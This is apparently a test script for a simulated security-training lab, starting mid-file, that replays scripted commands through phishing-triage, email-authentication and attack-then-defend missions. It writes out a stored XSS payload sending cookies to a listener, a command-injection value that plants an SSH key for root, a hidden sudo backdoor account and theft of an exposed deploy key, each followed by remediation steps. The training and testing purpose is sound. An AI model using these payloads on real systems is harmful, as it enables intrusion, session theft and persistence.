    ['sudo nano /usr/local/bin/watch.sh', write(), 'sudo bash /usr/local/bin/watch.sh', 'ls /var/www/site'],
    [
      'echo "* * * * * root bash /usr/local/bin/watch.sh" | sudo tee /etc/cron.d/watch',
      until('cat /var/log/watch.log', /(restored|moved)[^]*(restored|moved)/),
      'LISTEN',
    ],
    ['labcheck', FLAG],
  ],
  'ph-inbox': [
    [
      'cat contacts.txt',
      'grep "^From" inbox/*.eml',
      (o) => 'answer swiftcrate.example',
      find(/Swiftcrate <service@([^>]+)>/),
    ],
    ['grep href inbox/*.eml', find(/href="https:\/\/(intranet\.tayri\.lab\.[^/]+)\//)],
    ['inbox', 'inbox 3', (o) => `report ${sorted(o, true)}`, (o) => `keep ${sorted(o, false)}`],
    ['labcheck', FLAG],
  ],
  'ph-trace': [
    ['grep "^Reply-To" inbox/1.eml', find(/<([^>]+)>/)],
    ['cat servers.txt', 'head -20 inbox/1.eml', find(/by (relay\S+) with/)],
    ['grep "^Received" inbox/1.eml', find(/unknown \[([\d.]+)\]/)],
    [(o, m) => `whois ${m._ip}`, find(/abuse-mailbox: (\S+)/)],
    [(o, m) => `grep "\\[${m._ip}\\]" inbox/*.eml`, (o) => 'answer ' + (o.match(/inbox\/\d+\.eml:/g).length - 1)],
    [
      'ssh ops@mx1',
      (o, m) => `echo "${m._ip} REJECT" | sudo tee -a /etc/postfix/client_access.cidr`,
      'sudo systemctl reload postfix',
    ],
    ['labcheck', FLAG],
  ],
  'ph-auth': [
    ['dig northpeak.example TXT', find(/ip4:([\d.]+) /)],
    ['dig _spf.postfleet.example TXT', find(/ip4:(\S+) /)],
    ['grep "^Received" inbox/*.eml', find(/(\d)\.eml:[^\n]*unknown/)],
    ['grep -A3 "^Authentication" inbox/4.eml', find(/mailfrom=([\w.-]+)/)],
    [
      'cat senders.txt',
      'ssh ops@ns1',
      "sudo sed -i 's/v=spf1 +all/v=spf1 mx include:_spf.postfleet.example -all/' /etc/bind/db.tayri.lab",
      'sudo systemctl reload named',
    ],
    [
      "sudo sed -i 's/p=none/p=reject/' /etc/bind/db.tayri.lab",
      'sudo systemctl reload named',
      'dig _dmarc.tayri.lab TXT',
      says(/p=reject/),
    ],
    ['labcheck', FLAG],
  ],
  'ph-link': [
    ['grep href inbox/1.eml', (o) => `echo "${o.match(/u=([^"]+)"/)[1]}" | base64 -d`, find(/(\w+\.\w+@tayri\.lab)/)],
    ['curl -I http://go.linkhop.example/r', find(/Location: https:\/\/([^/]+)/)],
    [
      (o, m) => `curl https://${m._login}/portal`,
      says(/being built/),
      (o, m) => `curl -A "Mozilla/5.0" https://${m._login}/portal`,
    ],
    [(o, m) => `curl -s -A "Mozilla/5.0" https://${m._login}/portal | grep action`, find(/http:\/\/([\d.]+)/)],
    ['grep POST proxy.log', find(/\S+ \S+ (\w+) POST http:\/\/\d/)],
    [(o, m) => `curl -s -A "Mozilla/5.0" https://${m._login}/portal | grep batch`, FLAG],
  ],
  'ph-invoice': [
    ['grep -A3 "^Authentication" inbox/5.eml', find(/dmarc=(\w+)/)],
    ['grep Originating inbox/*.eml', find(/5\.eml:[^\n]*\[([\d.]+)\]/), (o, m) => `whois ${m._ip}`, says(/RENTED/)],
    ['grep TB inbox/*.eml', find(/5\.eml:.*(TB[\d-]+\d)/)],
    ['cat contacts.csv', find(/Mona Quill,(\S+?),/)],
    [(o, m) => `grep ${m._acct} payments.csv`, (o, m) => `sed -i '/${m._acct}/s/approved/hold/' payments.csv`],
    ['labcheck', FLAG],
  ],
  'ph-wave': [
    ['grep "^Received" inbox/1.eml', find(/\[([\d.]+)\]/)],
    [
      'ssh ops@mail01',
      (o, m) => `echo "${m._ip} REJECT" | sudo tee -a /etc/postfix/client_access.cidr`,
      'sudo systemctl reload postfix',
      until('sudo tail -5 /var/log/mail.log', /NOQUEUE: reject/),
    ],
    [
      (o, m) => `sudo grep -rl ${m._link}/signin /var/mail`,
      (o, m) => `sudo rm $(sudo grep -rl ${m._link}/signin /var/mail)`,
    ],
    ['sudo grep Login /var/log/mail.log', (o, m) => find(new RegExp(`user=<(\\w+)>, [^\\n]*rip=${m._ip},`))(o)],
    [
      (o, m) => pw(`sudo passwd ${m._who}`, 'Copper-otter-512', 'Copper-otter-512'),
      (o, m) => `sudo pkill -u ${m._who}`,
    ],
    [(o, m) => `sudo cat /home/${m._who}/.forward`, (o, m) => `sudo rm /home/${m._who}/.forward`],
    ['labcheck', FLAG],
  ],
  'pt-key': [
    ['gobuster dir -u http://shop.tayri.lab -w /usr/share/wordlists/dirs.txt', 'curl http://shop.tayri.lab/old'],
    ['curl -s -o deploy.key http://shop.tayri.lab/old/deploy.key', 'chmod 600 deploy.key'],
    ['ssh -i deploy.key deploy@shop.tayri.lab', 'cat customers.csv'],
    ['defend'],
    ['ssh ops@web01', 'sudo grep 203.0.113 /var/log/nginx/access.log', find(/GET \/old\/(\S+\.key) HTTP\S+ 200/)],
    ['sudo rm -r /var/www/shop/old', 'replay', says(/It still ends with/)],
    [
      'sudo cat /home/deploy/.ssh/authorized_keys',
      "sudo sed -i '/laptop/d' /home/deploy/.ssh/authorized_keys",
      'replay',
      says(/It is stopped/),
    ],
    ['labcheck', FLAG],
  ],
  'pt-session': [
    [
      'curl -d "author=me" --data-urlencode "body=<b>hello</b>" http://shop.tayri.lab/reviews',
      'curl http://shop.tayri.lab/reviews',
    ],
    [bg('python3 -m http.server 8000')],
    [
      `curl -d "author=me" --data-urlencode "body=<script>fetch('http://10.10.14.5:8000/?'+document.cookie)</script>" http://shop.tayri.lab/reviews`,
      'LISTEN',
    ],
    [(o) => `curl -b "session=${o.all.match(/session=(\w+)/)[1]}" http://shop.tayri.lab/admin`],
    ['defend'],
    ['ssh ops@web01', 'sudo grep 203.0.113 /var/log/nginx/access.log', find(/"POST (\S+)/)],
    [
      `sudo sed -i 's/escape_html = no/escape_html = yes/' /etc/shop/shop.conf`,
      'sudo systemctl restart nginx',
      'replay',
      says(/It still ends with/),
    ],
    ['sudo ls /var/lib/php/sessions', 'sudo rm /var/lib/php/sessions/sess_*', 'replay', says(/It is stopped/)],
    ['labcheck', FLAG],
  ],
  'pt-jump': [
    [pw('ssh deploy@shop.tayri.lab', 'dragon2025')],
    ['ls -la', 'cat backup-notes.txt', find(/backup@(\S+)/)],
    ['ssh -i ~/.ssh/files_key backup@files01', 'cat /srv/payroll/2026.csv'],
    ['defend'],
    ['ssh ops@files01', 'sudo grep Accepted /var/log/auth.log', find(/for backup from (\S+)/)],
    [
      'sudo ufw allow from 10.10.20.5 to any port 22',
      'sudo ufw allow from 10.10.20.20 to any port 873',
      'sudo ufw enable',
    ],
    ['replay', says(/got a shell on web01[^]*stopped[^]*It is stopped/)],
    ['exit', 'ssh ops@web01', pw('sudo passwd deploy', 'a-new-password-77', 'a-new-password-77')],
    ['labcheck', FLAG],
  ],
  'pt-backdoor': [
    ['curl -d "host=127.0.0.1; sudo -l" http://shop.tayri.lab/admin/ping'],
    [
      `curl --data-urlencode 'host=127.0.0.1; echo "ssh-ed25519 KEY-learner me" | sudo tee -a /root/.ssh/authorized_keys' http://shop.tayri.lab/admin/ping`,
    ],
    ['ssh root@shop.tayri.lab', 'cat /root/vault/cards.csv'],
    [
      'useradd helper',
      pw('passwd helper', 'quiet-door-88', 'quiet-door-88'),
      'echo "helper ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers',
    ],
    ['exit', pw('ssh helper@shop.tayri.lab', 'quiet-door-88'), 'sudo cat /root/vault/cards.csv'],
    ['defend'],
    ['ssh ops@web01', 'sudo grep www-data /var/log/auth.log', find(/COMMAND=\/usr\/bin\/(\w+)/)],
    [
      `sudo sed -i 's/ping_tool = on/ping_tool = off/' /etc/shop/shop.conf`,
      'sudo systemctl restart nginx',
      `sudo sed -i '/www-data/d' /etc/sudoers`,
      'replay',
      says(/It still ends with/),
    ],
    [
      'sudo cat /root/.ssh/authorized_keys',
      `sudo sed -i '/KEY-learner/d' /root/.ssh/authorized_keys`,
      'cat /etc/passwd',
      'sudo userdel -r helper',
      `sudo sed -i '/helper/d' /etc/sudoers`,
      'replay',
      says(/It is stopped/),
    ],
    ['labcheck', FLAG],
  ],
};

let bad = 0,
  steps = 0;
const fail = (m, t) => {
  bad++;
  console.log(`  [${m.id}] ${t}`);
};
const only = process.argv[2];
const V = process.argv.includes('-v');
for (const id of Object.keys(PLAY))
  if (!MISSIONS.some((m) => m.id === id)) {
    bad++;
    console.log('unknown mission in PLAY:', id);
  }
const older = fs.readFileSync(new URL('./play.mjs', import.meta.url), 'utf8');
for (const m of MISSIONS)
  if (!PLAY[m.id] && !older.includes(`'${m.id}': [`)) {
    bad++;
    console.log('no test plays this mission:', m.id);
  }
const shown = MISSIONS.filter((m) => PLAY[m.id] && (!only || only === '-v' || m.id === only));
async function play(m) {
  const w = newWorld({ speed: 0.002 }),
    r = m.build(w),
    p = new Progress(w);
  await w.ready;
  const mk = () => new Shell(w, w.hosts[r.entry.host], r.entry.user, {});
  const sh = mk();
  let sh2 = mk(),
    bgRun = null,
    opened = null;
  let all = '';
  const done = (i) => {
    try {
      return !!m.steps[i].check(p);
    } catch {
      return false;
    }
  };
  if (PLAY[m.id].length !== m.steps.length)
    return fail(m, `has ${m.steps.length} steps but the script has ${PLAY[m.id].length}`);
  m.steps.forEach((s, i) => {
    if (typeof s.do !== 'string' || !s.do || !s.hint) fail(m, `step ${i + 1} has no text or hint`);
  });
  for (let i = 0; i < m.steps.length; i++) {
    steps++;
    let o = '';
    const say = (s) => {
      s = strip(String(s));
      o += s;
      all += s;
      if (V) process.stdout.write(s);
    };
    if (done(i)) fail(m, `step ${i + 1} is already done before the learner does it`);
    if (m.steps[i].ask) {
      const e = { type: 'answer', v: 'surely wrong' };
      w.emit('answer', e);
      if (done(i)) fail(m, `step ${i + 1} accepts a wrong answer`);
      if (m.steps[i].ask.nope == null || m.steps[i].ask.why == null) fail(m, `step ${i + 1} has no feedback text`);
    }
    for (let cmd of PLAY[m.id][i]) {
      if (typeof cmd === 'function') {
        const s = new String(o);
        s.all = all;
        s.box = w.inbox?.list;
        s.match = (re) => o.match(re);
        cmd = cmd(Object.assign(s, {}), m);
      }
      if (cmd === FLAG) {
        const f = o.match(/FLAG\{[^}]+\}/)?.[0];
        if (f !== m._flag) fail(m, `step ${i + 1}: the flag did not appear on screen`);
        else w.emit('flag', { v: f, ok: true });
        continue;
      }
      if (cmd === 'WAIT') {
        await Promise.race([bgRun, new Promise((q) => setTimeout(q, 3000))]);
        continue;
      }
      if (cmd.write) {
        if (!m.steps[i].script) fail(m, `step ${i + 1} shows no script`);
        const { fs: disk, path, user } = opened;
        disk.put(path, cmd.write(m.steps[i].script, m), disk.get(path) ? {} : { owner: user.name });
        continue;
      }
      if (cmd.says) {
        if (!cmd.says.test(o)) fail(m, `step ${i + 1} does not say ${cmd.says}:\n${o.slice(-900)}`);
        continue;
      }
      if (cmd === 'LISTEN') {
        for (let t = 0; t < 200 && !done(i); t++) await new Promise((q) => setTimeout(q, 10));
        continue;
      }
      const c = typeof cmd === 'string' ? { line: cmd } : cmd;
      const A = [...(c.answers || [])];
      const io = { out: say, prompt: async () => (A.length ? A.shift() : null), clear() {}, edit: (x) => (opened = x) };
      if (V) say(`$ ${c.line}\n`);
      if (c.bg) {
        sh2 = mk();
        bgRun = sh2.exec(c.line, io);
        await new Promise((q) => setTimeout(q, 30));
        continue;
      }
      for (let t = 0; t < 60; t++) {
        const at = o.length;
        await (c.second ? sh2 : sh).exec(c.line, io);
        if (!c.until || c.until.test(o.slice(at))) break;
        await new Promise((q) => setTimeout(q, 25));
      }
    }
    if (!done(i)) {
      fail(m, `step ${i + 1} stays open: ${m.steps[i].do.slice(0, 70)}\n${o.slice(-600)}`);
      break;
    }
  }
  w.dispose();
}
for (const m of shown) await play(m);
for (const t of TRACKS) {
  const n = MISSIONS.filter((m) => m.track === t).length;
  if (n < 3) {
    bad++;
  }
  console.log(`${t.padEnd(20)} ${n} missions`);
}
console.log(`${shown.length} missions, ${steps} steps played, ${bad} problem(s)`);
process.exit(bad ? 1 : 0);
